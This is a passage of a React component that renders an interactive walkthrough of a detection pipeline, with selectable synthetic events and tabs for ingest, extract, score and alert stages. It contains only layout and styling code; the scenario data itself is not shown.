                    Tip: Skip inspecting features for +140 base points, or press [I] to verify signals cleanly for +100.
                  </p>
                </div>
              )}
            </>
          ) : (
            <>
              {/* Walkthrough Scenario Bar */}
              <div
                className="flex flex-wrap items-center gap-2 border-b px-4 py-3 sm:px-6"
                style={{
                  borderColor: 'var(--border-hairline)',
                  backgroundColor: 'var(--bg-elevated)',
                }}
                role="group"
                aria-label="Select synthetic pipeline event"
              >
                <span
                  className="font-mono-telemetry mr-2 text-[10px] uppercase tracking-[0.08em]"
                  style={{ color: 'var(--text-muted)' }}
                >
                  Event:
                </span>
                {WALKTHROUGH_SCENARIOS.map((item, idx) => {
                  const active = idx === scenarioIdx;
                  const isFlag = item.flagged;
                  return (
                    <button
                      key={item.id}
                      type="button"
                      onClick={() => setScenarioIdx(idx)}
                      aria-pressed={active}
                      className="font-mono-telemetry inline-flex items-center gap-1.5 rounded-[4px] border px-2.5 py-1 text-[11px]"
                      style={{
                        borderColor: active
                          ? isFlag
                            ? 'var(--accent-alert)'
                            : 'var(--accent-signal)'
                          : 'var(--border-hairline)',
                        backgroundColor: active
                          ? isFlag
                            ? 'var(--accent-alert-tint)'
                            : 'var(--accent-signal-tint)'
                          : 'var(--bg-surface)',
                        color: active
                          ? isFlag
                            ? 'var(--accent-alert)'
                            : 'var(--accent-signal)'
                          : 'var(--text-secondary)',
                      }}
                    >
                      <span>{item.label}</span>
                      <span className="text-[10px] opacity-80">[{item.badge}]</span>
                    </button>
                  );
                })}
              </div>

              <div
                role="tablist"
                aria-label="Pipeline stages"
                onKeyDown={handleStageKeyDown}
                className="grid grid-cols-2 border-b sm:grid-cols-4"
                style={{ borderColor: 'var(--border-hairline)' }}
              >
                {STAGES.map((item, idx) => {
                  const active = idx === stageIdx;
                  const isAlertStage = item.id === 'alert' && scenario.flagged;
                  return (
                    <button
                      key={item.id}
                      type="button"
                      role="tab"
                      aria-selected={active}
                      tabIndex={active ? 0 : -1}
                      onClick={() => setStageIdx(idx)}
                      className="font-mono-telemetry flex items-center justify-between border-b-2 px-4 py-3 text-left text-xs sm:px-6"
                      style={{
                        borderBottomColor: active
                          ? isAlertStage
                            ? 'var(--accent-alert)'
                            : 'var(--accent-signal)'
                          : 'transparent',
                        backgroundColor: active ? 'var(--bg-canvas)' : 'transparent',
                        color: active ? 'var(--text-primary)' : 'var(--text-muted)',
                      }}
                    >
                      <span>
                        <span className="mr-2 opacity-60">{item.num}</span>
                        {item.label}
                      </span>
                    </button>
                  );
                })}
              </div>

              <div className="p-5 sm:p-6" aria-live="polite">
                {stage.id === 'ingest' && (
                  <div className="space-y-4">
                    <p className="text-sm" style={{ color: 'var(--text-secondary)' }}>{stageData.summary}</p>
                    <pre className="font-mono-telemetry overflow-x-auto rounded-[6px] border p-4 text-xs leading-relaxed" style={{ borderColor: 'var(--border-hairline)', backgroundColor: 'var(--bg-canvas)', color: 'var(--text-primary)' }}>
                      <code>{stageData.payload}</code>
                    </pre>
                  </div>
                )}

                {stage.id === 'extract' && (
                  <div className="space-y-4">
                    <p className="text-sm" style={{ color: 'var(--text-secondary)' }}>{stageData.summary}</p>
                    <dl className="grid gap-3 sm:grid-cols-2">
                      {stageData.metrics.map((m) => (
                        <div key={m.key} className="flex items-center justify-between rounded-[6px] border px-4 py-3 font-mono-telemetry text-xs" style={{ borderColor: m.alert ? 'var(--accent-alert)' : 'var(--border-hairline)', backgroundColor: m.alert ? 'var(--accent-alert-tint)' : 'var(--bg-canvas)' }}>
                          <dt style={{ color: 'var(--text-secondary)' }}>{m.key}</dt>
                          <dd className="font-medium" style={{ color: m.alert ? 'var(--accent-alert)' : 'var(--accent-signal)' }}>{m.value}</dd>
                        </div>
                      ))}
                    </dl>
                  </div>
                )}

                {stage.id === 'score' && (
                  <div className="space-y-4">
                    <div className="flex flex-wrap items-baseline justify-between gap-2">
                      <p className="text-sm" style={{ color: 'var(--text-secondary)' }}>{stageData.summary}</p>
                      <p className="font-mono-telemetry text-sm font-medium">
                        <span style={{ color: scenario.flagged ? 'var(--accent-alert)' : 'var(--accent-signal)' }}>Score {stageData.scoreValue.toFixed(2)}</span>
                        <span style={{ color: 'var(--text-muted)' }}> / gate {stageData.threshold.toFixed(2)}</span>
                      </p>
                    </div>
                    <div className="relative h-3 w-full overflow-hidden rounded-[3px] border" style={{ borderColor: 'var(--border-hairline)', backgroundColor: 'var(--bg-canvas)' }}>
                      <div className="h-full" style={{ width: `${Math.round(stageData.scoreValue * 100)}%`, backgroundColor: scenario.flagged ? 'var(--accent-alert)' : 'var(--accent-signal)' }} />
                      <div className="absolute top-0 bottom-0 w-0.5" style={{ left: `${Math.round(stageData.threshold * 100)}%`, backgroundColor: 'var(--text-primary)' }} />
                    </div>
                    <ul className="grid gap-2 sm:grid-cols-2">
                      {stageData.breakdown.map((b) => (
                        <li key={b.rule} className="flex items-center justify-between rounded-[4px] border px-3 py-2 font-mono-telemetry text-[11px]" style={{ borderColor: 'var(--border-hairline)', backgroundColor: 'var(--bg-canvas)' }}>
                          <span style={{ color: 'var(--text-secondary)' }}>{b.rule}</span>
                          <span style={{ color: b.weight >= 0.2 ? 'var(--accent-alert)' : 'var(--text-muted)' }}>+{b.weight.toFixed(2)}</span>
                        </li>
                      ))}
                    </ul>
                  </div>
                )}

                {stage.id === 'alert' && (
                  <div className="rounded-[6px] border p-5" style={{ borderColor: scenario.flagged ? 'var(--accent-alert)' : 'var(--accent-signal)', backgroundColor: scenario.flagged ? 'var(--accent-alert-tint)' : 'var(--accent-signal-tint)' }}>
                    <div className="mb-1.5 font-mono-telemetry text-xs font-medium uppercase tracking-[0.06em]" style={{ color: scenario.flagged ? 'var(--accent-alert)' : 'var(--accent-signal)' }}>
                      {stageData.verdict}
                    </div>
                    <p className="mb-1 text-sm font-medium" style={{ color: 'var(--text-primary)' }}>Action: {stageData.action}</p>
                    <p className="text-sm" style={{ color: 'var(--text-secondary)' }}>{stageData.detail}</p>
                  </div>
                )}

                <div className="mt-5 flex items-center justify-between border-t pt-4" style={{ borderColor: 'var(--border-hairline)' }}>
                  <button type="button" onClick={() => setStageIdx((p) => Math.max(0, p - 1))} disabled={stageIdx === 0} className="font-mono-telemetry inline-flex items-center gap-1 rounded-[4px] border px-3 py-1.5 text-[11px] disabled:opacity-40" style={{ borderColor: 'var(--border-hairline)', backgroundColor: 'var(--bg-canvas)', color: 'var(--text-primary)' }}>
                    <ChevronLeft size={13} aria-hidden="true" /> Prev
                  </button>
                  <span className="font-mono-telemetry text-[11px]" style={{ color: 'var(--text-muted)' }}>Stage {stageIdx + 1} / {STAGES.length}</span>
                  <button type="button" onClick={() => setStageIdx((p) => Math.min(STAGES.length - 1, p + 1))} disabled={stageIdx === STAGES.length - 1} className="font-mono-telemetry inline-flex items-center gap-1 rounded-[4px] border px-3 py-1.5 text-[11px] disabled:opacity-40" style={{ borderColor: 'var(--border-hairline)', backgroundColor: 'var(--bg-canvas)', color: 'var(--text-primary)' }}>
                    Next <ChevronRight size={13} aria-hidden="true" />
                  </button>
                </div>
              </div>
            </>
          )}
        </div>
      </div>
    </section>
  );
}
